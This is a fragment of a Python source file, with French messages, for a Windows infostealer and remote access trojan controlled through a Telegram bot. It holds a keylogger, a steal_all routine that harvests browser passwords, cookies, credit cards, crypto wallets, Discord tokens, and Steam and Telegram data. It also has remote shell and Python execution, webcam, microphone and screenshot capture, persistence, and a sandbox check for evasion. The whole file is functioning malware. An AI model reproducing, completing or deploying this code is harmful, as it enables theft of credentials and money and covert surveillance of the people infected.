                    results.append(f"[{sub}]\n  {name} = {str(data)[:200]}")
                    i += 1
                except OSError: break
            winreg.CloseKey(k)
        except Exception:
            continue
    _send_text_tagged(results, "REGISTRY") if results else send_tagged("REGISTRY", "vide")

def cmd_installed():
    import winreg
    results = []
    for hive, sub in [
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall"),
        (winreg.HKEY_CURRENT_USER,  r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),
    ]:
        try:
            k = winreg.OpenKey(hive, sub)
            i = 0
            while True:
                try:
                    sub_name = winreg.EnumKey(k, i)
                    sk = winreg.OpenKey(k, sub_name)
                    try:
                        name, _, _ = winreg.QueryValueEx(sk, "DisplayName")
                        try: ver, _, _ = winreg.QueryValueEx(sk, "DisplayVersion")
                        except: ver = "?"
                        results.append(f"{name} — v{ver}")
                    except Exception:
                        pass
                    winreg.CloseKey(sk); i += 1
                except OSError: break
            winreg.CloseKey(k)
        except Exception:
            continue
    results = sorted(set(results))
    _send_text_tagged(results, "INSTALLED") if results else send_tagged("INSTALLED", "vide")

def cmd_kill(pid_str: str):
    try:
        pid = int(pid_str.strip())
        subprocess.run(["taskkill", "/PID", str(pid), "/F"], capture_output=True, timeout=5)
        send_tagged("KILL", f"PID `{pid}` terminé")
    except Exception as e:
        send_tagged("KILL", f"erreur: `{e}`")

def cmd_msgbox(msg: str):
    threading.Thread(target=lambda: ctypes.windll.user32.MessageBoxW(0, msg, "System", 0x10), daemon=True).start()
    send_tagged("MSGBOX", f"affiché: `{msg}`")

def cmd_wallpaper(url_or_path: str):
    import tempfile
    SPI_SETDESKWALLPAPER = 20
    path = url_or_path.strip()
    if path.startswith("http"):
        try:
            r   = _session().get(path, timeout=30)
            tmp = Path(tempfile.mktemp(suffix=".jpg"))
            tmp.write_bytes(r.content)
            path = str(tmp)
        except Exception as e:
            send_tagged("WALLPAPER", f"dl erreur: `{e}`"); return
    result = ctypes.windll.user32.SystemParametersInfoW(SPI_SETDESKWALLPAPER, 0, path, 3)
    send_tagged("WALLPAPER", f"{'OK' if result else 'KO'} — `{path}`")

def cmd_cd(path: str):
    try:
        os.chdir(path.strip())
        send_tagged("CD", f"`{os.getcwd()}`")
    except Exception as e:
        send_tagged("CD", f"erreur: `{e}`")

def cmd_ls(path: str = "."):
    try:
        p = Path(path.strip()); lines = []
        for item in sorted(p.iterdir()):
            try:
                stat = item.stat()
                typ  = "📁" if item.is_dir() else "📄"
                lines.append(f"{typ} {item.name:40} {stat.st_size:>12} B")
            except Exception:
                lines.append(f"? {item.name}")
        _send_text_tagged(lines, f"LS {p}") if lines else send_tagged("LS", "dossier vide")
    except Exception as e:
        send_tagged("LS", f"erreur: `{e}`")

def cmd_zip(path: str):
    import tempfile
    p = Path(path.strip())
    if not p.exists():
        send_tagged("ZIP", f"introuvable: `{path}`"); return
    zp = Path(tempfile.mktemp(suffix=".zip"))
    try:
        with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
            if p.is_dir():
                for fi in p.rglob("*"):
                    if fi.is_file():
                        try: z.write(fi, fi.relative_to(p.parent))
                        except Exception: pass
            else:
                z.write(p, p.name)
        _send_file_chunked(zp, caption=f"🗜 ZIP: `{path}`")
    except Exception as e:
        send_tagged("ZIP", f"erreur: `{e}`")
    finally:
        zp.unlink(missing_ok=True)

def cmd_screenshot_loop(interval: int = 30, count: int = 10):
    for i in range(count):
        screenshot()
        if i < count - 1: time.sleep(interval)
    send_tagged("SCRLOOP", f"terminé — {count} captures")

def cmd_token_decrypt(raw: str):
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base or not base.exists(): continue
        key = _browser_key(base, browser)
        if not key: continue
        try:
            payload = base64.b64decode(raw.split(":", 1)[-1] + "==")
            result  = _discord_aes_decrypt(payload, key)
            if result and len(result) > 20:
                send_tagged("DECRYPT", f"[{browser}] `{result}`")
                return
        except Exception:
            continue
    send_tagged("DECRYPT", "échec sur tous les browsers")

# ══════════════════════════════════════════════════════════════════════════════
# KEYLOGGER
# ══════════════════════════════════════════════════════════════════════════════

_keylog_buf    = []
_keylog_active = False
_keylog_thread = None
_keylog_lock   = threading.Lock()
_KEYLOG_FLUSH_N = 500
_KEYLOG_FLUSH_S = 60

def keystart():
    global _keylog_active, _keylog_thread, _keylog_buf
    if _keylog_active:
        send_tagged("KEYLOGGER", "déjà actif"); return
    keyboard = _import("keyboard"); _keylog_active = True; _keylog_buf = []

    def _on_key(ev):
        if not _keylog_active: return
        with _keylog_lock:
            _keylog_buf.append(ev.name)
            if len(_keylog_buf) >= _KEYLOG_FLUSH_N: _flush_keylog()

    keyboard.on_press(_on_key)

    def _auto_flush():
        while _keylog_active:
            time.sleep(_KEYLOG_FLUSH_S)
            with _keylog_lock:
                if _keylog_buf: _flush_keylog()

    _keylog_thread = threading.Thread(target=_auto_flush, daemon=True)
    _keylog_thread.start()
    send_tagged("KEYLOGGER", "démarré ✅")

def _flush_keylog():
    global _keylog_buf
    if not _keylog_buf: return
    text = " ".join(_keylog_buf)
    out  = Path(os.getenv("TEMP","")) / f"{hashlib.md5(b'kl').hexdigest()[:8]}.txt"
    out.write_text(text, encoding="utf-8")
    send_file(out, caption="⌨️ Keylog auto-flush")
    out.unlink(missing_ok=True)
    _keylog_buf = []

def keydump():
    global _keylog_active
    _keylog_active = False
    try: _import("keyboard").unhook_all()
    except Exception: pass
    with _keylog_lock:
        if not _keylog_buf: send_tagged("KEYLOG", "vide"); return
        _flush_keylog()

# ══════════════════════════════════════════════════════════════════════════════
# HELPER SEND
# ══════════════════════════════════════════════════════════════════════════════

def _send_text_tagged(results: list, tag: str, empty_msg: str = None, footer: str = ""):
    if not results:
        body = empty_msg if empty_msg else f"{tag}: vide"
        if footer: body += f"\n*Diag:*\n{footer}"
        send_tagged(tag, body); return
    sep  = "\n\n" if tag in ("BROWSER CREDS", "CREDIT CARDS") else "\n"
    text = sep.join(results)
    temp_path = Path(os.getenv("TEMP", "."))
    out = temp_path / f"{hashlib.md5(tag.encode()).hexdigest()[:8]}.txt"
    try:
        out.write_text(text, encoding="utf-8")
    except OSError:
        out = Path(".") / f"{hashlib.md5(tag.encode()).hexdigest()[:8]}.txt"
        out.write_text(text, encoding="utf-8")
    cap = f"📄 *{tag}* — {len(results)} entrées"
    if footer: cap += f"\nDiag: {footer[:200]}"
    send_file(out, caption=cap)
    out.unlink(missing_ok=True)

# ══════════════════════════════════════════════════════════════════════════════
# STEAL_ALL
# ══════════════════════════════════════════════════════════════════════════════

def steal_all():
    sysinfo()
    tasks = [
        steal_browsers, steal_cookies, steal_cc, steal_autofill,
        steal_history, steal_discord, steal_wallets, steal_extensions,
        steal_steam, steal_telegram, steal_wifi, steal_files,
        steal_clipboard, screenshot, steal_firefox,
        cmd_passwords, cmd_processes, cmd_netstat, cmd_registry, cmd_installed,
    ]
    with ThreadPoolExecutor(max_workers=10) as ex:
        futs = {ex.submit(fn): fn.__name__ for fn in tasks}
        for fut in as_completed(futs, timeout=180):
            try:
                fut.result()
            except Exception as e:
                send_tagged("TASK ERR", f"`{futs[fut]}`: `{e}`")

# ══════════════════════════════════════════════════════════════════════════════
# DEPS CHECK
# ══════════════════════════════════════════════════════════════════════════════

def _check_deps() -> str:
    missing = []
    for mod in ["win32crypt","win32cred","Crypto.Cipher.AES","mss","keyboard","psutil","PIL","pyaudio","cv2"]:
        try: _import(mod)
        except Exception: missing.append(mod)
    return "OK" if not missing else "MISSING: " + ", ".join(missing)

# ══════════════════════════════════════════════════════════════════════════════
# C2 LOOP
# ══════════════════════════════════════════════════════════════════════════════

_last_update   = 0
_POLL_INTERVAL = 2
_MAX_BACKOFF   = 60

def _get_updates():
    global _last_update
    try:
        r = _session().get(
            f"{_bot_url()}/getUpdates",
            params={"offset": _last_update + 1, "timeout": 30, "limit": 10},
            timeout=35,
        )
        data = r.json()
        if not data.get("ok"): return []
        updates = data["result"]
        if updates: _last_update = updates[-1]["update_id"]
        return updates
    except Exception:
        return []

_DISPATCH = {
    "/info":        sysinfo,
    "/steal_all":   steal_all,
    "/browsers":    steal_browsers,
    "/cookies":     steal_cookies,
    "/cc":          steal_cc,
    "/autofill":    steal_autofill,
    "/history":     steal_history,
    "/discord":     steal_discord,
    "/wallets":     steal_wallets,
    "/extensions":  steal_extensions,
    "/steam":       steal_steam,
    "/telegram":    steal_telegram,
    "/wifi":        steal_wifi,
    "/files":       steal_files,
    "/clipboard":   steal_clipboard,
    "/screen":      screenshot,
    "/webcam":      webcam_snap,
    "/keystart":    keystart,
    "/keydump":     keydump,
    "/persist":     persist,
    "/firefox":     steal_firefox,
    "/passwords":   cmd_passwords,
    "/processes":   cmd_processes,
    "/netstat":     cmd_netstat,
    "/registry":    cmd_registry,
    "/installed":   cmd_installed,
}

def _handle(text: str, from_chat: int):
    if str(from_chat) != _chat_id(): return
    text = text.strip()
    if text in _DISPATCH:
        threading.Thread(target=_DISPATCH[text], daemon=True).start(); return
    if text.startswith("/sh "):
        threading.Thread(target=lambda: shell(text[4:]), daemon=True).start()
    elif text.startswith("/py "):
        threading.Thread(target=lambda: exec_py(text[4:]), daemon=True).start()
    elif text.startswith("/dl "):
        threading.Thread(target=lambda: dl_file(text[4:]), daemon=True).start()
    elif text.startswith("/ul "):
        parts = text[4:].split(" ", 1)
        if len(parts) == 2:
            threading.Thread(target=lambda: ul_file(parts[0], parts[1]), daemon=True).start()
        else:
            send_tagged("UL", "Usage: `/ul <url> <dest>`")
    elif text.startswith("/kill "):
        threading.Thread(target=lambda: cmd_kill(text[6:]), daemon=True).start()
    elif text.startswith("/msgbox "):
        cmd_msgbox(text[8:])
    elif text.startswith("/wallpaper "):
        threading.Thread(target=lambda: cmd_wallpaper(text[11:]), daemon=True).start()
    elif text.startswith("/cd "):
        cmd_cd(text[4:])
    elif text.startswith("/ls"):
        path = text[3:].strip() or "."
        threading.Thread(target=lambda: cmd_ls(path), daemon=True).start()
    elif text.startswith("/zip "):
        threading.Thread(target=lambda: cmd_zip(text[5:]), daemon=True).start()
    elif text.startswith("/mic"):
        parts = text.split()
        secs  = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 10
        threading.Thread(target=lambda: cmd_microphone(secs), daemon=True).start()
    elif text.startswith("/scrloop"):
        parts = text.split()
        interval = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 30
        count    = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 10
        threading.Thread(target=lambda: cmd_screenshot_loop(interval, count), daemon=True).start()
    elif text.startswith("/decrypt "):
        cmd_token_decrypt(text[9:].strip())
    elif text == "/help":
        cmds = " ".join(sorted(list(_DISPATCH.keys()) + [
            "/sh","/py","/dl","/ul","/kill","/msgbox",
            "/wallpaper","/cd","/ls","/zip","/mic","/scrloop","/decrypt",
        ]))
        send_tagged("HELP",
            f"{cmds}\n\n"
            "/sh `<cmd>` — shell\n"
            "/py `<code>` — exec Python\n"
            "/dl `<path>` — download fichier ou dossier\n"
            "/ul `<url> <dest>` — upload fichier\n"
            "/kill `<pid>` — kill process\n"
            "/msgbox `<texte>` — popup écran\n"
            "/wallpaper `<url|path>` — fond d'écran\n"
            "/cd `<path>` — changer dossier\n"
            "/ls `<path>` — lister dossier\n"
            "/zip `<path>` — zipper et envoyer\n"
            "/mic `<secondes>` — enregistrer micro\n"
            "/scrloop `<interval> <count>` — screenshots périodiques\n"
            "/decrypt `<token_brut>` — déchiffrer token Discord"
        )

def exec_py(code: str):
    import io, contextlib
    buf = io.StringIO()
    try:
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            exec(code, {"__builtins__": __builtins__})
    except Exception as e:
        buf.write(f"\nException: {e}")
    send_tagged("PY EXEC", f"```\n{buf.getvalue()[:3800]}\n```")

def c2_loop():
    deps = _check_deps()
    send_tagged("ONLINE",
        f"🟢 *Connecté*\n"
        f"Host: `{socket.gethostname()}`\n"
        f"User: `{os.getenv('USERNAME')}`\n"
        f"Exe:  `{sys.executable}`\n"
        f"Deps: `{deps}`\n"
        f"/help pour la liste des commandes"
    )
    backoff = _POLL_INTERVAL
    while True:
        try:
            updates = _get_updates()
            backoff = _POLL_INTERVAL
            for upd in updates:
                msg = upd.get("message") or upd.get("edited_message")
                if not msg: continue
                txt     = msg.get("text", "")
                chat_id = msg.get("chat", {}).get("id")
                if txt and chat_id:
                    threading.Thread(target=_handle, args=(txt, chat_id), daemon=True).start()
        except Exception:
            backoff = min(backoff * 2, _MAX_BACKOFF)
        time.sleep(backoff + random.uniform(0, 1))

# ══════════════════════════════════════════════════════════════════════════════
# ENTRY POINT
# ══════════════════════════════════════════════════════════════════════════════

def run():
    if not getattr(sys, 'frozen', False):
        _install_deps()
    if _check_sandbox():
        return
    _jitter(base=3, spread=2)
    threading.Thread(target=steal_all, daemon=True).start()
    threading.Thread(target=c2_loop, daemon=False).start()

if __name__ == "__main__":
    run()